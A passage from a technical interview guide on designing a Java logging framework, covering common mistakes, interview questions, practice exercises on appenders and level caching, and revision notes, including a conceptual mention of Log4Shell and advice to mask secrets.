| Build or buy | Build for the interview | Use Logback or Log4j 2 | Always in production |

## Common mistakes

**A static `LogUtil.log(String)` and nothing else.** It cannot be configured per component, cannot change destinations, and cannot be tested. Interviewers want the logger, appender and formatter split.

**Checking the level after building the message.** The whole point of the level is to avoid work. Check first, then format.

**Unbounded async queues.** They hide a slow destination until the heap is exhausted.

**Forgetting to clear the MDC.** Pooled threads carry one request's ID into the next request's lines, which sends investigators down the wrong trail.

**Appenders that throw.** Logging failures must never break business operations.

**Duplicated lines from additivity.** Attaching the same appender at two levels of the tree without `additive=false` prints every line twice.

**Interpreting message content.** Any lookup or template syntax evaluated in messages is an injection vulnerability.

> [!MISTAKE] Logging secrets
> Passwords, tokens, full card numbers and personal data end up in logs more often than anywhere else, because a debug line prints a whole request object. Mask at the source (a `toString()` that redacts), and add a formatter-level filter for known patterns as a second defence.

## Interview perspective

A logging-framework interview typically runs: five minutes clarifying levels, destinations, formats and async needs; ten on the class diagram; fifteen coding the logger, an appender and a formatter; and the remainder on hierarchy, async behaviour and thread safety.

> [!INTERVIEW] What a strong answer sounds like
> "The logger is a facade with a name, an optional level and appenders. Names form a tree; the effective level comes from the nearest ancestor with one, and events climb to parent appenders unless additivity is off. The level check is the first statement, and messages use placeholders so disabled calls cost a comparison. Appenders own I/O and locking; formatters own layout. An async appender is a decorator with a bounded queue and one writer thread — when it fills, I drop debug and info and block for warnings and errors. Events are immutable and carry an MDC snapshot, so the writer thread can format them safely."

Questions to expect:

- **Why separate appenders and formatters?** The same event goes to several destinations in different formats.
- **How does level inheritance work?** Nearest ancestor with an explicit level.
- **How do you avoid the cost of disabled debug logs?** Check first; placeholders; suppliers for expensive arguments.
- **How do you make logging asynchronous, and what happens when the queue is full?** Decorator, bounded queue, single writer, discard and block policy, flush on close.
- **How do you keep lines from different threads from mixing?** Lock per appender or a single writer.
- **How do you add a request ID to every line?** MDC, set in a filter, cleared in `finally`, copied into events.
- **Why did Log4Shell happen, and how does your design avoid it?** Message interpolation of lookups; treat messages as data.

## Practice

### Exercise 1 (easy): a level filter per appender

Make it possible to attach an appender that writes only WARN and above, even when its logger is at DEBUG — for example, an "errors" file alongside a full console.

> [!HINT] Hint
> The logger decides whether an event is created; the appender can still decide whether to write it.

> [!HINT] Solution
> Write a decorator: `record ThresholdAppender(Level min, Appender delegate) implements Appender { public void append(LogEvent e) { if (e.level().compareTo(min) >= 0) delegate.append(e); } public void close() { delegate.close(); } }`. Attach `new ThresholdAppender(Level.WARN, errorsFileAppender)` to the root. No other class changes. Test it by attaching a `ListAppender` through the threshold, logging one DEBUG and one WARN, and asserting the list holds only the WARN.

### Exercise 2 (medium): cached effective levels

`effectiveLevel` walks the parent chain on every call. Cache it per logger and keep it correct when any ancestor's level changes.

> [!HINT] Hint
> Children need to be told when an ancestor changes. Either keep a list of children and push updates down, or keep a global configuration version number.

> [!HINT] Solution
> The simplest correct approach is a version stamp. Give `LoggerContext` a `volatile int version`, incremented by every `setLevel` call. Each `Logger` stores `volatile int cachedVersion` and `volatile Level cachedLevel`. In `effectiveLevel`, if `cachedVersion == ctx.version` return `cachedLevel`; otherwise walk the chain, store the result and the version. A level change invalidates every cache at once with one write, and the next call on each logger recomputes. Logback instead keeps child lists and pushes the new effective level down the subtree, which makes reads a single field access. Test: set ROOT to INFO, read `cart`, set `com.shop` to DEBUG, and assert `cart` now reports DEBUG.

### Exercise 3 (hard): a size-based rolling file appender

Write an appender that writes to `app.log`, and when the file would exceed a byte limit, renames `app.log` to `app.1.log` (shifting older files up to `app.3.log`, deleting the oldest) and starts a fresh `app.log`. It must be safe when several threads log at once.

> [!HINT] Hint
> Track the current size in a field instead of asking the file system on every write. The rename sequence and the switch to a new stream must happen under the same lock as writes.

> [!HINT] Solution
> Fields: `Path dir`, `long maxBytes`, `int keep`, `Formatter f`, `OutputStream out`, `long size`. In a `synchronized append(e)`: compute `byte[] line = (f.format(e) + "\n").getBytes(UTF_8)`; if `size + line.length > maxBytes && size > 0`, call `roll()`; then `out.write(line)` and `size += line.length`. `roll()`: close `out`; delete `app.<keep>.log` if present; for `i` from `keep - 1` down to 1, move `app.<i>.log` to `app.<i+1>.log` if present; move `app.log` to `app.1.log`; open a new `app.log` and set `size = 0`. Catch `IOException` inside `append`, record it on an internal status list and skip the event rather than throwing. Test by writing to a temporary directory with a 200-byte limit from four threads, then assert that no file exceeds the limit, at most `keep + 1` files exist and every remaining line is complete. Wrapping this appender in `AsyncAppender` removes the rolling pause from callers.

## Quick revision {#quick-revision}

- Classes: `Logger` (facade: name, parent, level, appenders, additivity), `LoggerContext` (creates and wires loggers), `LogEvent` (immutable), `Appender` (destination, owns I/O and locking), `Formatter` (layout), `MDC` (per-thread context).
- Levels: ordered enum; enabled when `level >= effective level`. Effective level = nearest ancestor with an explicit level.
- Additivity: events climb to parent appenders until a non-additive logger. Duplicate lines = same appender at two levels.
- Cheap when disabled: level check first, `{}` placeholders, suppliers for expensive arguments (arguments are evaluated eagerly).
- Async appender = Decorator + bounded queue + one writer thread. Logback default: 256 events; drop TRACE/DEBUG/INFO when under 20% capacity remains; block for WARN/ERROR unless never-block. `close()` drains with a poison pill. Crash loses the queue.
- Concurrency: one lock per appender or one writer thread; per-thread order kept; MDC snapshot in each event; clear MDC in `finally`.
- Safety: never interpret message text (Log4Shell); escape JSON and newlines; mask secrets; never throw from an appender.

## Key takeaways {#key-takeaways}

- A logging framework separates what is logged (immutable events), where it goes (appenders) and how it looks (formatters), with the logger as a small facade.
- Dotted names form a tree that gives inherited levels and additive routing, which is how Logback and Log4j 2 configure large applications.
- Disabled logging must cost one comparison; check the level before doing any other work.
- Asynchronous output is a decorator with a bounded queue, and the full-queue policy is a deliberate choice about which events you can afford to lose.
- Thread safety in logging is about whole lines, per-thread order and context that does not leak between requests.
- A logger must treat messages as data; the moment it evaluates them, it becomes an attack surface.
